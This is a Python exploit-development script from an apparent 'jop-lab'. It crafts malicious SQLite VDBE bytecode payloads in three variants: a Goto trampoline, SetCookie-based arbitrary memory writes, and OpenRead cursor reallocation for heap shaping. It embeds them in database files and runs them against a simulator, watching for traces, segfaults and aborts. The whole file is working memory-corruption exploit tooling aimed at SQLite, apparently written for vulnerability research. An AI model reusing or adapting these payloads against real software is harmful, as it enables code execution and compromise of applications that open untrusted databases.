#!/usr/bin/env python3
"""exp_shape.py - jop-lab shape experiment: after the swap write, resume the
original tail of the hijacked blob Vdbe (NotExists -> Column -> ResultRow ->
Halt) instead of Halt immediately, so that blobSeekToRow sees SQLITE_ROW and
does NOT finalize the statement (which is where the first frees came from).

Payload layout (901 bytes, 25 aOp slots):
  slots 0..7  : Goto(8)            trampoline (entry pc=4)
  slot 8      : SetCookie 2, 301, <dyn>   pivot MemPage.aData low32
  slot 9      : SetCookie 2, 0,   <dyn>   the write (swap)
  slot 10     : Goto(14)
  slots 11..13: Noop
  slot 14     : NotExists  p1=0 p2=17 p3=1   (pc for "not found" -> 17)
  slot 15     : Column     p1=0 p2=2  p3=1
  slot 16     : ResultRow  p1=1 p2=0
  slot 17     : Halt

usage: exp_shape.py [--tag sh1] [--call 0|1] [--trace 1|0]
"""
import argparse, os, subprocess, sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, '..', '..'))
sys.path.insert(0, os.path.join(REPO, 'agents', 'arb-write'))
import gen_pw, mkprog, gen_dyn_fce5  # noqa: E402

WORK = os.environ.get('WORK', '/tmp/jop-lab')
SIM = os.path.join(WORK, 'sim_jop')


def shaped_payload():
    ops = [mkprog.op('Goto', p2=8) for _ in range(8)]
    ops.append(mkprog.op('SetCookie', p1=2, p2=301, p3=0))
    ops.append(mkprog.op('SetCookie', p1=2, p2=0, p3=0))
    ops.append(mkprog.op('Goto', p2=14))
    ops += [mkprog.op('Noop') for _ in range(3)]
    ops.append(mkprog.op('NotExists', p1=0, p2=17, p3=1))
    ops.append(mkprog.op('Column', p1=0, p2=2, p3=1))
    ops.append(mkprog.op('ResultRow', p1=1, p2=0))
    ops.append(mkprog.op('Halt'))
    return mkprog.make_payload(ops)


def shaped_payload2():
    # v2: reopen a cursor on the blob table (root 27, db 2) then resume the
    # original tail: NotExists(0,17,1) -> Column(0,2,1) -> ResultRow(1,0) -> Halt
    ops = [mkprog.op('Goto', p2=8) for _ in range(8)]
    ops.append(mkprog.op('SetCookie', p1=2, p2=301, p3=0))
    ops.append(mkprog.op('SetCookie', p1=2, p2=0, p3=0))
    ops.append(mkprog.op('OpenRead', p1=0, p2=27, p3=2, p4type=-3, p4=3))
    ops.append(mkprog.op('NotExists', p1=0, p2=16, p3=1))
    ops.append(mkprog.op('Column', p1=0, p2=2, p3=1))
    ops.append(mkprog.op('ResultRow', p1=1, p2=0))
    ops.append(mkprog.op('Halt'))
    return mkprog.make_payload(ops)


def shaped_payload3():
    # v3: OpenRead with nField=6 forces allocateCursor to grow (frees the old
    # 440-byte cursor block BEFORE the swap); then NotExists/Column, then the
    # two SetCookie ops (swap), then ResultRow (SQLITE_ROW, no finalize).
    ops = [mkprog.op('Goto', p2=8) for _ in range(8)]
    ops.append(mkprog.op('OpenRead', p1=0, p2=27, p3=2, p4type=-3, p4=6))   # slot 8
    ops.append(mkprog.op('NotExists', p1=0, p2=17, p3=1))                  # slot 9
    ops.append(mkprog.op('Column', p1=0, p2=2, p3=1))                      # slot 10
    ops.append(mkprog.op('SetCookie', p1=2, p2=301, p3=0))                 # slot 11 (dyn)
    ops.append(mkprog.op('SetCookie', p1=2, p2=0, p3=0))                   # slot 12 (dyn)
    ops.append(mkprog.op('ResultRow', p1=1, p2=0))                         # slot 13
    ops += [mkprog.op('Noop') for _ in range(3)]                           # 14..16
    ops.append(mkprog.op('Halt'))                                          # slot 17
    return mkprog.make_payload(ops)


def run(tag='sh1', call=0, trace=1, mx=40, marker=0x1234ABCD, target=0x40, variant='v1'):
    if variant == 'v3':
        pay = shaped_payload3()
        gen_dyn_fce5.P3_OFFS = [11 * 40 + 12, 12 * 40 + 12]
        gen_dyn_fce5.PROG_SLOT = 8
    elif variant == 'v2':
        pay = shaped_payload2()
    else:
        pay = shaped_payload()
    ok, est, out = mkprog.check_framing(pay)
    print('framing ok=%s est=%d outlen=%d' % (ok, est, len(out)))
    src = os.path.join(WORK, 'src_%s.db' % tag)
    db = os.path.join(WORK, '%s.db' % tag)
    outdb = os.path.join(WORK, 'o%s.db' % tag)
    gen_pw.build(src, pay, 42, 1016, None)
    gen_dyn_fce5.build(src, db, mode='dyn', nrow=2, target=target, marker=marker, kind='write')
    env = dict(os.environ, NB_JOP_ARM='1', NB_JOP_CALL=str(call), NB_JOP_TRACE=str(trace),
               NB_JOP_MAX=str(mx), NB_SETCOOKIE='1', NB_FTSTAB='1')
    p = subprocess.run([SIM, 'run', db, outdb], capture_output=True, text=True, env=env, timeout=120)
    open(os.path.join(WORK, '%s.err' % tag), 'w').write(p.stderr)
    open(os.path.join(WORK, '%s.out' % tag), 'w').write(p.stdout)
    print('=== %s exit=%d' % (tag, p.returncode))
    for l in (p.stdout + p.stderr).splitlines():
        if any(k in l for k in ('VACUUM main INTO', 'NBSETCOOKIE iDb=2 idx=301', 'NBSETCOOKIE iDb=2 idx=0 ',
                                'NBFTSTAB_DUMP', 'NBJOP_', 'NBSEGV ', 'NBABORT')):
            print(' ', l[:250])
    return p


if __name__ == '__main__':
    ap = argparse.ArgumentParser()
    ap.add_argument('--tag', default='sh1')
    ap.add_argument('--call', type=int, default=0)
    ap.add_argument('--trace', type=int, default=1)
    ap.add_argument('--max', type=int, default=40)
    ap.add_argument('--variant', default='v1')
    a = ap.parse_args()
    run(a.tag, a.call, a.trace, a.max, variant=a.variant)
